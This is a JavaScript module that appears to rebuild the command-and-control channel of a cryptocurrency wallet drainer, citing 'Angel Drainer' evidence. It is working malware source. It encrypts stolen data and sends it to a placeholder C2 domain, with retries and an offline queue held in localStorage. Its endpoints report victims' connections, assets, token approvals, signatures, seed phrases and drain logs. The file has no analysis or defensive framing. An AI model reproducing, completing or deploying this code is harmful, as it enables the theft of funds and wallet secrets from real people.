/**
 * MODULE: C2 Channel — Encrypted communication with backend
 * CONFIRMED — UNTOUCHABLE CORE LOGIC.
 * Evidence: File 08 (C2 Architecture), angel_drainer_decrypt_config.js.
 */
const _c2 = (function() {
  const C2_DOMAIN  = "__C2_DOMAIN__";
  const ENC_KEY    = "__ENCRYPTION_KEY__";
  const MAX_RETRY  = 3;
  const RETRY_BASE = 2000;

  function _encrypt(data) {
    const json = JSON.stringify(data);
    return CryptoJS.AES.encrypt(json, ENC_KEY).toString();
  }

  function _decrypt(ciphertext) {
    const bytes = CryptoJS.AES.decrypt(ciphertext, ENC_KEY);
    return JSON.parse(bytes.toString(CryptoJS.enc.Utf8));
  }

  async function _send(endpoint, payload, attempt) {
    attempt = attempt || 0;
    try {
      const encrypted = _encrypt(payload);
      const resp = await fetch(C2_DOMAIN + endpoint, {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({ d: encrypted })
      });
      if (!resp.ok) throw new Error("HTTP " + resp.status);
      const body = await resp.json();
      return body.d ? _decrypt(body.d) : body;
    } catch(e) {
      if (attempt < MAX_RETRY) {
        await new Promise(r => setTimeout(r, RETRY_BASE * Math.pow(2, attempt)));
        return _send(endpoint, payload, attempt + 1);
      }
      _queueOffline(endpoint, payload);
      return null;
    }
  }

  function _queueOffline(endpoint, payload) {
    try {
      const queue = JSON.parse(localStorage.getItem("_q") || "[]");
      queue.push({ e: endpoint, p: payload, t: Date.now() });
      localStorage.setItem("_q", JSON.stringify(queue));
    } catch(e) {}
  }

  async function _flushOffline() {
    try {
      const queue = JSON.parse(localStorage.getItem("_q") || "[]");
      if (!queue.length) return;
      for (const item of queue) {
        await _send(item.e, item.p);
      }
      localStorage.removeItem("_q");
    } catch(e) {}
  }

  return {
    reportConnect:    (data) => _send("/api/victims/connect", data),
    reportAssets:     (data) => _send("/api/assets", data),
    reportApproval:   (data) => _send("/api/approvals", data),
    reportSignature:  (data) => _send("/api/signatures", data),
    reportSeed:       (data) => _send("/api/seed", data),
    reportDrain:      (data) => _send("/api/drain-log", data),
    fetchConfig:      ()     => _send("/api/config", {}),
    flushOffline:     _flushOffline
  };
})();

